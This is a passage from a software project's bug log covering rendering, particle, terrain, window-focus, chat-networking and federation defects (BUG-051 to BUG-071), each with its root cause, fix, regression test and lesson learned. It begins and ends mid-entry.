phase (sizes read world coordinates, colors read neighbouring floats).

**Why nothing caught it**: default-off setting, so the rig never exercised the path
(portable sandbox boots default config), and the byte-parity claim lived in a comment
with no check that could fail.

**Countermeasures**: sim now packs 13 floats by hand into array<f32> (keeps the tight
52-byte layout the CPU path was optimized to); showcase IPC gained a gpu_precip flip
key; permanent vantage ground-snow-gpu exercises the experimental path with the bug
signature in its regressions. **Open gap**: no mechanical Rust-vs-WGSL layout check
exists; any shared-buffer struct change still relies on eyes. Toolsmith candidate.

## BUG-051: Snow followed the camera into orbit, second recurrence (fixed v0.1073.0)

**Found**: 2026-07-31 by the operator ("The snow is in space again"), FTL orbit view
with Snow active. **Class history**: v0.1064 fixed rain persisting to space in low
flight with a surface_mode + altitude < 4000 m gate.

**Root cause of the recurrence**: the gate read surface_altitude_m.unwrap_or(0.0).
The altitude readout is None whenever no surface is frame-locked (reset every frame
on the FTL/fly branch), so "no reading" was treated as "0 m, standing on the
ground" and the gate passed in deep space. Fixed to map_or(false): no reading = no
precipitation. Single choke point, covers both CPU and GPU paths.

**Countermeasure**: permanent vantage orbit-snow-gate (blue-marble camera + Snow +
gpu_precip) expects ZERO flakes in frame; ground-snow-gpu proves the fix does not
kill legitimate snowfall. Both captured clean on v0.1073.0.

**Lesson**: unwrap_or on an Option encodes a default-state ASSUMPTION. For gates,
absence of data must fail SAFE (here: not-near-surface), never default to the
permissive branch.

## BUG-052: Settings VSync OFF panics the app at boot (FIXED v0.1315.0, as BUG-077; closed 2026-09-28)

**Closed 2026-09-28.** This is the crash BUG-077 found again on 2026-09-18
and fixed in v0.1315.0: the present-mode change is now recorded by
`Renderer::set_vsync` and applied at the START of the next frame, before the
surface texture is acquired (`renderer/surface.rs`,
`apply_pending_surface_config`), which is the "defer the reconfigure" fix
this entry proposed. The entry stayed OPEN, and the only item in the Open Bugs
list, for ten days after the fix and two months after it was filed. Re-proved on v0.1403.0: a probe-rig boot with `vsync: false` in the rig's config.json logged `[Surface] present mode AutoVsync -> AutoNoVsync (applied before the frame)`, entered the world and captured blue-marble-12000km with panics=0 and no "window is in use" line in run.log.

The original report follows.

**Found**: 2026-07-31, by the clouds domain pass's perf agent while trying to lift the
present-pacing cap off frame-time measurement. Reproduced DETERMINISTICALLY twice on
v0.1073.1. NOT operator-reported yet, and NOT a clouds bug - filed separately because it
is shipped and user-facing (any user who turns VSync off in Settings > Graphics).

**Symptom**: with `vsync: false` in config.json the app dies during world entry. Every
subsequent IPC request times out. Log sequence:

```
ERROR wgpu_hal::dx12  ResizeBuffers failed: The application made a call that is invalid... (0x887A0001)
ERROR wgpu_core::device::global  surface configuration failed: window is in use
PANIC ... In Surface::configure / Invalid surface
```

**Mechanism (unconfirmed, this is the reading of the log, not a diagnosed fix)**: the
boot-frame settings-apply calls `Renderer::set_vsync` (`src/renderer/mod.rs:1305`); the
requested present mode differs from the current one, so `surface.configure` runs - and it
appears to run while a swapchain image is still acquired. With `vsync: true` the mode
matches, no reconfigure happens, and the same rig boots and runs normally. A second,
NON-fatal instance of the same "window is in use" configure shows up occasionally at boot
even with vsync on, which is what suggests a race rather than something specific to the
present mode. Likely shape of the fix: defer the reconfigure to the top of the next
frame, before the surface texture is acquired.

**Why it also matters to engineering**: with vsync off, `frame_ms` becomes a continuous
measurement instead of one bounded by the refresh interval. `blue-marble-12000km` reads
exactly 16.1 ms in every configuration because it is present-capped, so it can never show
a per-feature delta. Fixing this unblocks the cleanest perf-measurement path we have.

**Acceptance**: toggle VSync off in Settings > Graphics on a normal boot, and again under
`HUMANITY_NO_FOCUS=1`; expect 0 PANIC in run.log and a frame rate that rises above the
refresh interval.

## BUG-053: Disabling rain froze it mid-air instead of clearing (fixed v0.1076.0)

**Found**: 2026-07-31 by the operator ("it just freezes in place like time
stopped"), GPU particle path. **Root cause**: leaving rain/snow skips the whole
GPU block, so simulate() stops dispatching, but the pool's live count and vertex
buffer keep their last state and the draw renders the stale verts every frame.
**Fix**: deactivate_gpu_particles() (live = 0) runs every frame the path is
inactive; draw skips at live == 0, the recycling sim re-seeds on reactivation.
Verified with an in-session rain-to-Clear transition at the rig: zero residual
streaks.

**Class note**: third GPU-pool defect in two days (BUG-050 stride, BUG-051 gate,
BUG-053 lifecycle). The pattern: state the CPU path managed implicitly (emitter
lists rebuilt per frame) that the GPU pool must manage explicitly.

## BUG-054: Terrain vanished and reappeared on a ~6 s cycle while standing still (fixed v0.1077.0)

**Found**: 2026-07-31 by the operator; root-caused from his own run.log (78 of 880
diag ticks collapsed, 20 of them to a single 389-million-px triangle at 11 m).

**Root cause**: patches the selector DEPENDS ON but never draws (split parents,
provably-invisible drops) were invisible to both LRU eviction guards. At maxed
terrain sliders the patch cache genuinely reaches its 1536 MiB cap, eviction
engages, and the oldest entries are exactly these load-bearing never-drawn
patches; evicting one stalls restricted descent and the subtree collapses to one
giant leaf until the rebuild, 120 frames later, forever. Standing still made it
worse BY CONSTRUCTION: a frozen draw set leaves only these as eviction victims.

**Why no rig run ever saw it**: fresh rig configs use the default patch budget
(3072), where the cache never approaches the cap and eviction never fires. The
enabling condition only exists at slider max (12288 + split_px 2).

**Fix**: `Selection::required` reports every built node the walk depended on
without drawing; the LRU stamps draws AND required each frame. Guarded by
`required_patches_are_reported_and_losing_one_collapses_the_cover` (structural:
descendants of an evicted required node vanish and an ancestor takes over as one
leaf). Rig re-run at the operator's exact settings shows healthy ramps and zero
collapse ticks; the conclusive validation is the next long parked session.

**Still open from the same investigation** (parked in PRIORITIES): the root-cause
alternative (do not let a provably-invisible child block its parent at all), and
a real secondary find: the v0.1062 arena rebalance over-corrected, vertex arena
now binds first (130k "vertex arena full" warnings, 1.2-2.4k classic fallbacks
per frame vs the commit's claimed 0-374).

## BUG-055: Every "quiet" background boot could steal focus when nobody was typing (fixed v0.1081.0)

Agent-booted HumanityOS instances kept yanking the operator out of games/videos
despite THREE prior countermeasures (env var v0.828, create-visible-inactive
v0.1069, no_focus.txt marker v0.1079). Verbose foreground tracing on 2026-07-31
proved the v0.1069 mechanism NEVER worked: a window created VISIBLE is activated
by the system whenever no foreground input lock is held, i.e. exactly when the
operator is watching rather than typing. Every earlier "verified quiet"
measurement had passed only because active typing held the input lock. The trace:
`background=true` logged correctly, window foreground from sample 0 anyway.

Fix (two layers, `src/engine/launch_focus.rs`):
1. POLICY INVERSION: focus requires proof of a human launch -- explorer.exe as
   the parent process (real double-click; toolhelp32 FFI) or HUMANITY_TAKE_FOCUS
   (set only by `just play` / `just launch`; updater restart scripts propagate).
   Scripts get background BY DEFAULT; a DEAD parent also means background (only
   script launchers exit instantly -- the first hostile test caught this fallback
   pointing the wrong way and stealing).
2. MECHANISM: all windows now create HIDDEN (hidden windows cannot activate);
   background instances are shown via raw ShowWindow(SW_SHOWNOACTIVATE) +
   SetWindowPos(HWND_BOTTOM), which never activates regardless of input-lock
   state. winit's set_visible(true) always activates on Windows -- never use it
   for a background window.

Guard: `tests/focus_optin_lint.rs` pins HUMANITY_TAKE_FOCUS to an allowlist so
no script or agent definition can ever set it. Verified: hostile dead-parent
boot with the operator's browser foregrounded stayed focus-clean across a
24-sample trace; probe rig still enters the world and captures.

LESSON for any future focus work: a focus test is only valid when NO input lock
is held (nobody typing). Test with a detached spawn whose parent exits, sampling
GetForegroundWindow -- not by watching whether a window "seems" to come up behind.

## BUG-056: Tree canopies shaded as bark -- transmission and flutter dead on 5 of 8 species (fixed v0.1081.0)

Backlit crowns on sakura/momiji/oak/birch/acacia read as black shards (canopy/sky
luma ratio 0.026 measured; real foliage is ~0.5). Root cause: tree_mesh::blade()
emitted foliage through PlantMeshBuilder::tri2, which never sets the organ tag,
so ORGAN_BIT_LEAF (bit 19) stayed clear, `is_leaf` was false in
90-fragment-main.wgsl, and every leaf took the BARK shading branch. The
subsurface transmission shipped in v0.1078 and the leaf flutter shipped in
v0.1080 never executed on any of those species (palm alone used b.leaf()).
This was also the mechanism behind the operator's "textures look like one big
chlorophyll sheet with leaf cutouts" report.

Fix: plant_mesh gains pub(crate) set_organ(); blade() tags Organ::Leaf around
its tri2 calls. After: ratio 0.448, dark fraction 22.8%, independently
reproduced by an adversarial reviewer with its own PNG classifier.

Guards: tree_mesh unit test asserts procedural species emit leaf-tagged
geometry (pre-fix count was exactly 0); fuji-forest-ground vantage carries a
quantified NO-black-backlit-canopy regression with its classifier spelled out.

LESSON: when a "missing feature" is reported (no transmission, no flutter),
check whether the feature is GATED ON A TAG the geometry never sets before
building more feature. Two shipped features were dead for 3 releases because
the gate bit was never written.

## BUG-057: The night side glowed -- four unlit-light leaks (fixed v0.1083.0)

Operator: "check all the shaders/textures to make sure they're not slipping in
emissiveness anywhere... I think the beach water might be as well." A three-way
audit (shader terms, asset inventory, night captures) found and MEASURED four
defects, each pixel-predicted before fixing:

1. **Trees sunlit at midnight.** The celestial pass stamped sun intensity as a
   constant 2.5 day and night; only terrain (type 12) has a per-fragment
   terminator gate, so every tree/prop rendered warm-lit against black ground
   (trunks 19.7 mean luma vs terrain 0.0). Fix: renderer.celestial_sun_day,
   camera-local day factor scaling the stamped intensity (lib.rs computes it
   beside the sky's day term; 1.0 off-planet).
2. **Leaf transmission un-gated.** The subsurface term was not multiplied by any
   light amount; an up-facing leaf at midnight scored backlit ~1.0 against the
   below-horizon sun. Now scaled by the day factor (shader reads
   sun_direction.w * 0.4).
3. **Beach/underwater in-scatter was a constant.** vec3(0.008,0.030,0.055)
   added un-multiplied: the through-water half of a coastal frame was
   BIT-IDENTICAL at noon and midnight (measured 8,41,63 both). This was the
   operator's suspected beach glow. Now scaled by daylight; the noon frame is
   unchanged, the night frame goes dark.
4. **Night fog rendered at daytime brightness.** The weather-fog sky tint used
   lum.max(0.25), resurrecting a light-independent floor after the sky was
   correctly day-scaled to zero (measured 139/143/147 vs predicted 139/143/146
   -- exact). Floor removed; fog scatters the light that exists.

Also closed from the audit: home MIRRORS kept 1.6 emissive (same class as the
v0.780 window fix, missed); space_dust was the only alpha-blended emitter with
nonzero emissive (0.6 -> 0.0); the MaterialUniforms doc comment claimed "z/w
unused" when w is emissive AND repurposed as a data channel by types 12/15/18
(comment now warns -- that lie is how the next glow bug gets written).

Verified: rebuilt, re-ran the audit's own six night scenarios -- Fuji forest at
local midnight is black with stars through the canopy (and rolled fog stayed
dark, covering #4); beach noon vs night now differ (bright turquoise vs
near-black). Captures in the session scratchpad night-out/.

LESSON: additive light terms must name what LIGHT they scatter. Any term added
to final color carrying only albedo/geometry factors is a night-glow bug by
construction. And the emissive slot doubling as a type-specific data channel
means "grep for emissive" is not an audit -- walk every `+` in the color path.

## BUG-058: Fir and pine rendered NOTHING in a shipped build (fixed v0.1086.0)

Release bundles carry no assets/models/ (build-desktop.yml ships data/ +
icons + shaders only), and the near-tree loader had no fallback for
model-backed species: the glTF parse failed, a sentinel was cached, the atlas
tile stayed empty, and the card discarded on alpha - so the only two conifers
in the game were invisible AT EVERY DISTANCE for anyone who downloaded it.
The dev checkout masked it for months because the models exist there; every
vegetation fidelity number to date blended 62 non-shipping photoscans.

Fix: on parse failure the loader now builds the species PROCEDURALLY (fir
and pine carry form:"conifer" in trees.ron), at the SPECIES height, cached
under the proc key and fed to the card baker; the draw site derives use_proc
from the sentinel and switches stem/scale/suffixes together. The scale had
to branch BEFORE the TREE_MODEL_H divisor - the naive fallback (build proc,
keep the model-scale math) draws a 381 m fir, because TREE_MODEL_H are
~1.3-unit sapling scans (critic catch, journaled before implementation).

Guard: fuji-forest-ground carries a "FIR AND PINE MUST BE VISIBLE IN A
SHIPPED BUILD" regression naming all three legs of the hole.

LESSON: the dev checkout is a strictly RICHER environment than the shipped
product. Any feature keyed on an asset's presence needs a fallback tested
with the asset ABSENT - and the rig junctions the full repo, so rig green
does not cover it.

## BUG-059: The cluster-sprite bake ran every frame (fixed v0.1088.3)

The v0.1088.0 card wiring called bake_cluster_sprites unconditionally inside
the near-tree block, which is PER-FRAME - the moved>12m hysteresis closes
ABOVE the call, not around it. Every consumer below is guarded by cache
checks, so from frame 2 the ~90 ms blocking bake (device.poll Wait) was
computed and discarded: 1,671-4,576 [Cluster] lines per session on three
independent rigs, eating the entire frame budget (fuji 8.5 fps). Found by a
domain-pass challenger agent measuring a different thing entirely.

Fix: bake only when a clustered species lacks its card cache entry. After:
6 [Cluster] lines per session, 24.5 fps / 40.7 ms at the same vantage.

LESSON: "runs once" must be enforced by a guard you can point at, not by
assumption about the enclosing block - the near-tree block LOOKS like a
once-per-arrival block and is not. And a frame-time regression right after
a wiring change is the wiring until proven otherwise - I attributed the
drop to card draw cost without measuring.

## BUG-060: Leaf/grass transmission was sign-inverted, unphysical, and unshadowed (fixed v0.1095.0)

The foliage transmission lobe computed dot(V, L - N*d) - which peaks when the
sun is IN FRONT of the leaf, the exact opposite of the standard backlit form -
at coefficient 1.05, which exceeds a leaf's own maximum diffuse response by
1.32x, and it bypassed the shadow map entirely. Measured: the term supplied
73% of all grass luminance; removing it made grass:terrain mean luminance
exactly 1.00. This was the operator's "grass glows while the land is dark"
dawn report, and the same block exists byte-identical in the tree canopy path.
Diagnosed by A/B shader hot-patching with per-pixel frame differencing.

Fix (both type-20 and type-23 blocks): correct lobe sign, coefficient 1.05 ->
0.15 (+0.35 -> 0.06 on the backlit floor), multiplied by sun_shadow.

LESSON: "reads as ambient bounce" comments hide magnitude bugs - any additive
light term needs its coefficient justified against the surface's own diffuse
peak, and NO sun-derived term may skip the shadow map.

## BUG-061: Strip-light endpoints tracked the player (fixed v0.1095.0)

LINE lights pack endpoint B in the `dir` field (cos_outer <= -1.5 sentinel).
The orbital-station translation offset `pos` and never `dir`, so all 10 home
strip lights became segments stretching from the station down to the RENDER
ORIGIN - which in surface mode is rigidly welded to the player (frozen
camera.position; walking moves the frame anchor instead). The shader's
closest-point-on-segment math then pooled faint cool-white light at the
player's feet, tracking them through jumps - the operator's report and their
player-space-vs-world-space hypothesis, exactly. Bonus damage: the light
tiler binned those segments as planet-sized spheres, flooding all 144 tiles
and silently evicting real lights at TILE_CAP=64. Invisible to every probe
rig because dev teleports reset camera.position ~52 m up, parking the stray
endpoints underground - only a player who walks out of the home could see it.

Fix: line-sentinel lights offset dir too; overlay_objects (the one list the
station translation missed) now offsets as well.

LESSON: a position living in a field named `dir` is invisible to every
translation site. Fields that change meaning per-variant need a translate()
method that knows, not a convention. And probe rigs share the dev-teleport
blind spot - operator-path reproductions matter.

## BUG-062: SSAO estimator painted an aura around every tree (fixed v0.1100.0)

The operator: "trees seem to have a kind of aura around them that's altering
the color of the grass behind them." Measured at their settings: a symmetric
6.6-9.5% darkening hugging every trunk silhouette, decaying by ~70-80 px,
gone with ssao_strength=0. Aerial haze, god rays, and foliage mip-bleed all
refuted by A/B measurement.

Root cause (assets/shaders/ssao.wgsl, v0.901 estimator): depth-only occlusion
with a 0.4-1.6 m "full occluder" window and a 48 px screen-disc cap that
binds for everything nearer than ~29 m. Ground behind a trunk is exactly
1.6 m-class nearer, so every trunk shaded ground it never touched. No normal
meant grazing ground planes also self-occluded (broad ground darkening).
There was no blur pass to blame - the estimator itself was the halo.

Fix (v0.1100 rebuild): reconstruct view-space positions from depth (true
focal length in pixels replaces the px-per-radian approximation), build a
surface normal from neighbor depths choosing the smaller-delta side per axis
(edges don't smear), cosine-weighted occlusion above the tangent plane, hard
range falloff at 2x a 0.4 m radius (was 1.6 m), screen disc capped 16 px
(was 48). Foreground objects now fail the range falloff; on-plane taps have
~zero cosine. Deferred (fenced, not half-done): applying AO to the ambient
term inside the PBR shader instead of multiplying the tone-mapped frame
needs a depth prepass - tracked in PRIORITIES.

LESSON x2: (1) a missing blur was the WRONG hypothesis - "add bilateral
blur" would have blurred a fundamentally wrong signal; diagnose the
estimator before the filter. (2) The probe rig's default settings produced a
CLEAN FALSE NEGATIVE on this bug (ssao 0.55 vs operator 0.96, dense-grass
filter broken by veg_density mismatch); the same measurement at operator
settings separated 0.905 vs 1.018. A rig verdict is a verdict about the
rig's settings - probe-sweep now records graphics settings in its manifest
and offers --operator-config.

## BUG-063: Sapling photoscans stretched 19x into metre-wide leaves (fixed v0.1101.0)

The operator's v0.1100 captures showed large pale blades lying flat across the
grass, roughly a metre long, plus black slivers of the same shape and
near-black fronds against the sky.

All one asset: the fir and pine PHOTOSCANS. They are scans of ~1 m saplings,
and trees.ron gives those species 22 m and 16 m, so the draw site's uniform
scale (species_height / model_height) ran 13.7-19.2x and multiplied EVERY
triangle - each 3-7 cm needle spray became a 0.5-1.9 m sheet. Measured from
the capture by calibrating against the authored grass height band: blades
0.72-1.74 m where co-located grass tufts read 0.30-0.54 m.

The pale/black split was a SECOND bug in the same asset: material type 19 had
no transmission term at all, while the sun term is shadow-gated, the fill is
N.L-gated and the ambient floor is 0.005. So a face pointing away from the sun
rendered at 1/255. The pixel population was bimodal - thousands of blown-out
and thousands of exactly (1,1,0), almost no mid-tones - which is the signature
of a missing transmission term, not of a shading gradient.

Fix: the near-tree loader computes each scan's AABB height and REJECTS one
whose species would stretch it past MAX_MODEL_STRETCH (3.0), falling back to
the existing BUG-058 procedural path. Type 19 gained the type-20 leaf
transmission, gated on params.w so furniture and machines sharing the type do
not transmit.

LESSON: this was invisible to every release-path check because the SHIPPED
build has no assets/models/ and has always taken the procedural fallback. A
dev-checkout-only artifact survives exactly as long as verification only ever
runs the shipped path. Also: no scale factor turns a sapling into a mature
tree - the branching architecture differs, not just the size - so "we have a
scan of that species" is not the same as "we can use it at that height".

## BUG-064: BUG-060's shadow gate reached two of three foliage branches (fixed v0.1101.0)

BUG-060 (v0.1095) established that no sun-derived term may skip the shadow map
- a leaf in shadow receives no sun to transmit. The fix was applied to the
type-20 procedural leaf and type-23 grass branches. The type-21 CLUSTER CARD
branch has the same backlit term and did not get it, so cards standing inside
another tree's shadow kept emitting at full strength and shaded crowns glowed.

Found by an adversarial review of an unrelated diagnosis, not by any gate.

Fix: type 21's backlit term now multiplies by sun_shadow, same as its twins.

LESSON: a fix applied by search-and-edit stops at the occurrences you happened
to search for. When a rule is "every X must do Y", enumerate every X - and
prefer a shared helper the branches call over three copies of a formula.

## BUG-065: Cluster cards never used the mip chain built for them (fixed v0.1101.0)

v0.1090 gave foliage cluster cards a full alpha-coverage-preserving mip chain,
a trilinear sampler and anisotropy_clamp 8, specifically to stop them crawling
at distance, and recorded that as fixed. The shader fetch was
textureSampleLevel(..., 0.0) - an explicit LOD 0, which bypasses both the mip
chain and the anisotropy. Type 19 had the same forced-LOD-0 fetch against
1024x1024 photoscan atlases.

Fix: both branches sample with textureSampleGrad using the gradients already
computed in uniform control flow at the top of the fragment shader.

LESSON: the evidence for "cards now carry their full mip chain" was the UPLOAD
code. Nothing verified that the shader asked for a mip. When a fix spans a
CPU-side resource and a GPU-side fetch, the claim is only true if BOTH ends
were checked - and the checkable end is the rendered result, not the setup.

## BUG-066: A timer named cpu.patch_build charged 2,030 lines (fixed v0.1102.0)

A canopy increment appeared to cost 35 ms per frame (`cpu.patch_build` 3.84 ->
38.56 ms, 30 fps -> 11 fps). A release was held for it. There was no
regression: on the vantage the repo designates for frame-time work the new
build was FASTER (-3.0 ms GPU, -0.7 ms CPU, -81 MB VRAM).

Three independent errors produced the phantom, and all three are worth knowing:

1. THE TIMER. The `cpu.patch_build` RAII guard lived until the whole
   `if chunked_on` block closed - about 2,030 lines - so it also charged patch
   draw batching, the near-tree loader, twelve glTF parses, procedural
   fallbacks, the cluster-sprite bake, grass, the far-tree card sheet and the
   water shell. A ONE-TIME ~2.4 s world-entry bake landed in a per-frame stage
   and the frame EMA smeared it across ~20 frames.
2. THE CONTROL. `.probe-rig/data` is a SYMLINK to the repo's `data/`, and
   serde ignores unknown fields - so the "before" exe read the NEW trees.ron
   and already had every cluster card the change added. The A/B had no control
   at all; the thing under test was in both arms.
3. THE VANTAGE. `fuji-forest-ground` says in its own `_perf_floor_note` that it
   must NOT be used for A/B frame-time work (it keeps getting heavier for ~40 s;
   a prior audit measured 2.15x across byte-identical runs). Use
   `ground-storm-inslab`.

Fix: the stage ends where patch build ends (2.51 ms measured), the remainder is
charged to a bucket that names its own contents and the split that finishes the
job.

LESSON: a measurement is a claim about a stage, a build, and a scene, and it is
only as true as the weakest of the three. Before trusting a delta, check that
the stage measures what its NAME says, that the control arm genuinely lacks the
thing under test, and that the scene is one that repeats. Two of these three
were documented in the repo already and I did not read them.

## BUG-067: Every card gate silently exempted the species that needed it (found v0.1102)

Three gates - `cluster_sprite_geometry_fits_its_card`,
`near_blades_stay_inside_the_card_shell`, and
`cluster_cards_reach_target_lai_and_fit_the_budget` - all begin by skipping any
species with no `clusters` block. Fir, pine, acacia and palm have none, so four
of eight species sit outside EVERY blade and card gate. Their own stdout is the
proof: every reported line names only sakura, momiji, oak and birch.

Those four are exactly the species whose crowns are raw blade triangles with no
card mass to hide inside, which is what the operator sees as scattered darts on
a conifer. The gate skipped precisely the case it exists to catch.

Contrast `crown_depth_is_a_real_live_crown_ratio`, which filters to broadleaf
and then asserts `seen > 0`. That non-vacuity guard is the whole difference.

LESSON: a filter at the top of a gate is a silent exemption list. Any gate that
skips rows must assert how many rows it actually examined - and when the skipped
set is non-empty, that set belongs in a DATED allowlist, not in an `if` nobody
can see the effect of.

## BUG-068: The card-hide radius promised models that never drew - three proxies in three releases (fixed v0.1110.2)

The renderer is told a radius inside which every terrain tree CARD must discard,
because "a real 3D model stands here". That radius is a PROMISE, and three
successive rules each computed a PROXY for it instead of the thing itself. Each
proxy broke exactly where it parted from the promise.

- **v0.995, the view-culled draw count.** "Fewer than 64 trees drew, so the set
  is sparse, so hide cards across the whole window." With half the set always
  behind the camera that misfired constantly, hiding cards over ground the
  64-tree budget never covered. Symptom: a bare ring riding with the player.
- **v0.1107, the budget-th tree.** The nearest-sorted set's budget-th tree was
  taken to mark where models end. Measured, 45.2% of frames had hide radius >
  the model distance, so a 34-52 m treeless ring rode with the player.
- **v0.1110.1, the farthest tree that DREW.** Correct only if the draw order is
  perfectly nearest-first, and it is not: the harvest re-sorts every 12 m of
  walking while the camera keeps moving, so trees ahead of the player overtake
  the ranking. Measured over a 40 m walk at Fuji, forest density 0.6: up to 32
  orphaned trees per frame at the shipped budget (48 at 400 m), in an 11.5 m
  band, **100% of them ahead of the direction of travel**. The count is zero
  right after a re-harvest and worst just before the next, so the hole PULSES at
  the 12 m walk period. Operator: "the billboards for the lower LOD trees just
  kind of phase out of existence instead of actually shifting to a higher LOD."

Compounding it, a hardcoded `600` was passed as the harvest's `max_n` while the
draw budget was 1024. The harvest walks, gates, ground-samples and SORTS the
whole disc before truncating, so that cap bought nothing except destroying the
information the draw loop needs - which is why raising the draw budget from 1024
to 4096 changed literally nothing.

**Fix (v0.1110.2)**: `terrain::near_trees::ModelCoverage` derives the radius from
the NEAREST TREE THAT GOT NO MODEL - budget exhausted, or mesh not yet streamed,
a case every earlier rule was blind to. The harvest cap is now `budget + 256`, so
the budget is always the binding constraint, because the budget is the only cap
the draw loop can observe. It fails safe: worst case a card shows inside a model,
where the model hides it.

**LESSON**: when a value is a PROMISE to another subsystem, compute the promise,
not a correlate of it. Write the promise down as a sentence first ("every card
inside this radius has a model in it") and check the expression against the
sentence. Also: a single-frame test passes on all three broken rules - only a
MOVING camera exposes any of them, so the gate walks 40 m and asserts the fixture
saturates the cap, or it would quietly stop exercising the bug.

## BUG-069: Forest density was a process-global that two streams read separately (fixed v0.1111.0)

Two independent code paths decide which trees exist: the card bake inside a
terrain patch, and the near 3D-model harvest. `near_trees.rs` states the contract
in its own comment - they "MUST stay byte-identical" - because a card with no
model behind it discards in the colour pass while STILL CASTING SHADE (the shadow
pass deliberately does not mirror the card-distance discards). Both read the
density from `TREE_DENSITY_BITS`, a process-global atomic, for themselves.

They could disagree two ways.

- **Rounding.** The bake rounded twice (`round(round(800 * d) * cos(lat))`), the
  harvest once. `count` is not a loop bound - it is the right-hand side of the
  survival gate `item >= count * vw` - so it decides WHICH items live. Measured
  over all 43,478 northern cells: **32.51% disagree at density 0.6294**, 26.69%
  at 0.6295. Not clean even at the shipped default: exactly one cell row splits
  at 0.6, iy 10727 at 21.2 degrees north, so a real latitude band through Mexico,
  India and Vietnam shipped with cards that had no models.
- **Split-brain.** A slider move changed what the next patch bake emitted at
  once, but the harvest only re-ran every 12 m of walking.

It also caused a ~50% test flake, because one test wrote the atomic mid-run and a
sibling in the same binary read it.

**Fix (v0.1111.0)**: density is an explicit argument of both streams, sourced
once per frame, and the per-cell count comes from ONE function. The atomic is
DELETED rather than kept as a bridge; callers that want ground geometry and do
not care what grows on it take a fixed `AGNOSTIC_TREE_DENSITY` pinned to the
shipped default by a test. The invariant is now stated and gated: *every tree
card that can be on screen has a 3D model standing in it*, which holds because
the enumeration is monotone in density (each item's randoms depend only on its
index, and both the loop bound and the survival threshold rise together, so a
higher density yields a strict superset).

**LESSON**: a value two subsystems must agree on exactly is not a global, it is
an ARGUMENT. A global makes the agreement a matter of timing; an argument makes
it a matter of type-checking. The same reasoning kills the test flake for free -
there is no shared mutable state left to fight over. And when the rounding of a
shared quantity is duplicated, the duplicate IS the bug: one function, two
callers.

## BUG-070: Chat's "optimistic" connected flag froze the whole app during server outages (fixed v0.1122.0)

**Report:** "the app froze while I was sitting inside of it watching the chat.
I had to Alt+F4" (operator, 2026-08-13, during the Namecheap maintenance
outage).

**Root cause, one word wide:** `WsClient` initialized `connected: true` with
the comment "optimistic; we'll detect disconnection on poll". That one lie
had two independent consequences whenever the relay was unreachable:

1. The reconnect backoff (5s doubling to 60s) NEVER engaged: the
   reset-on-success block gated on `is_connected()`, which was true the
   instant each attempt spawned, so attempts reset to zero every cycle and
   the log showed "attempt 1" forever, every ~26 s.
2. The channel-history fetch gated on the same lie and fired every cycle:
   an inline `ureq::get().call()` with NO timeout ON THE RENDER THREAD.
   With the host null-routed, each call blocked ~21 s on the OS connect
   timeout (error 10060). Twenty-one-second freezes with five-second gaps
   reads as "the app is frozen"; run.log stops mid-cycle at the moment of
   the Alt+F4.

**Fix (three layers, v0.1122.0):**
- `LinkState { Connecting, Connected, Dropped }` replaces the bool: only
  the network thread's `__CONNECTED__` sentinel proves Connected, only
  failure/close proves Dropped, and the teardown path gates on
  `is_dropped()` so a still-handshaking client is not ripped down early.
- The history fetch moved to a background thread with real timeouts
  (4 s connect / 8 s total), result drained non-blocking via a channel
  (`net_route::chat_history_pump`). A 21 s render stall is now impossible
  by construction, even against a slow-but-alive server.
- The WebRTC bind log no longer dumps the full ~5 KB identity hex every
  reconnect cycle (it was most of a 318 KB run.log by itself).

**Falsifiable tests:** `ws_client::tests::fresh_spawn_is_connecting_not_connected`
(a never-accepting listener holds the client in Connecting; the old code
fails this instantly by claiming Connected) and
`refused_connect_becomes_dropped_never_connected`.

**Lesson:** an "optimistic" status flag is a check that cannot fail wearing
a friendly name. Status booleans must be earned by the event they claim,
never pre-granted; and any network call reachable from the render thread
must carry an explicit timeout, because the OS default is 21 seconds of
frozen UI.

## BUG-071: Federation was seven independent defects deep, each alone fatal (fixed v0.1123.0)

Zero peers ever federated (live DB: 0 federation rows, ever). The 2026-08-12
investigation found three defects; the repair found four more. The full set,
each independently fatal to the handshake or the data flow:

1. **The identify gate ate every inbound hello.** The pre-bind socket loop
   accepted only Identify/IdentifyResponse; a peer relay's FederationHello
   hit `_ => continue` and vanished. Fixed: a dedicated pre-bind arm hands
   the socket to `federation::run_inbound_peer`, which authenticates by
   server key + operator trust tier instead of the user challenge.
2. **The welcome reply went to local chat clients.** `handle_federation_hello`
   pushed FederationWelcome into `broadcast_tx` (the fan-out to signed-in
   users) instead of the peer's socket. Fixed: the handler returns the
   welcome; the peer loop sends it on the socket it owns.
3. **Hello signature preimage mismatch.** Sender signed `"{ts}"`; verifier
   checked `"{ts}\n{ts}"`. Fixed: canonical `"fed_hello\n{server_id}\n{ts}"`
   both sides.
4. **Fed-chat signature preimage mismatch.** Sender signed
   `"{content}\n{ts}\n{channel}"`; verifier expected
   `"fed_chat\n{from}\n{channel}\n{content}\n{ts}"`. Fixed: sender now
   signs the verifier's canonical form.
5. **A URL-added peer could never match a key-identified hello.**
   /server-add files peers under their URL; a hello self-identifies by
   public key; the lookup compared only id/url. Fixed: match by the pinned
   public key too (pinned at add time by the server-info discovery fetch,
   which channel-binds it to the URL the operator chose to trust).
6. **Verify/persist split-brain.** The verifying chat handler only
   broadcast (never persisted); the persisting path (outbound pump) never
   verified. Fixed: one shared `handle_peer_message` for both directions,
   calling the verifying handler, which now persists before broadcasting.
7. **History erased federated lines on restart.** `load_recent_messages`
   filtered `msg_type='chat'`, so the rows store_federated_message wrote
   "to survive restarts" were never loaded again. Fixed: loader includes
   federated_chat.

Also closed in the same arc: empty-signature profile gossip was accepted
(an empty string was a skeleton key over every cached profile; now no
signature, no cache write) and user sockets could inject federation
messages (hello/chat/gossip arms removed from the bound-user loop; those
are server-to-server messages and arrive only on authenticated peer
sockets).

**Proof:** tests/federation_two_relays.rs boots two complete relays in one
process on real localhost sockets and asserts the handshake completes
through the identify gate, a signed chat line replicates and persists
across servers, a Dilithium3-signed profile gossips across, and unsigned
gossip is refused. The test's own development caught defects 6 and 7 live
(green handshake, silent chat leg) plus a test-side check-that-cannot-fail
(set_channel_federated returns Ok(false) on a missing row and .expect()
swallowed it).

**Lesson:** nothing about this code path had ever run end to end, and every
layer had been "finished" separately. A feature whose halves are each
tested but whose WHOLE has never executed once is not dormant, it is
unbuilt; the two-relay test is now the definition of federation working.

**Defect 8, found live after all seven (fixed v0.1127.0):** the first
production deployment handshook both directions but dropped every message
arriving on an OUTBOUND socket. The dialer registered its connection under
the URL it dialed while messages self-identify their origin by public key,
so the source-identity check ("peer sent chat claiming server_id X,
dropped") rejected everything the peer relayed back. The two-relay test
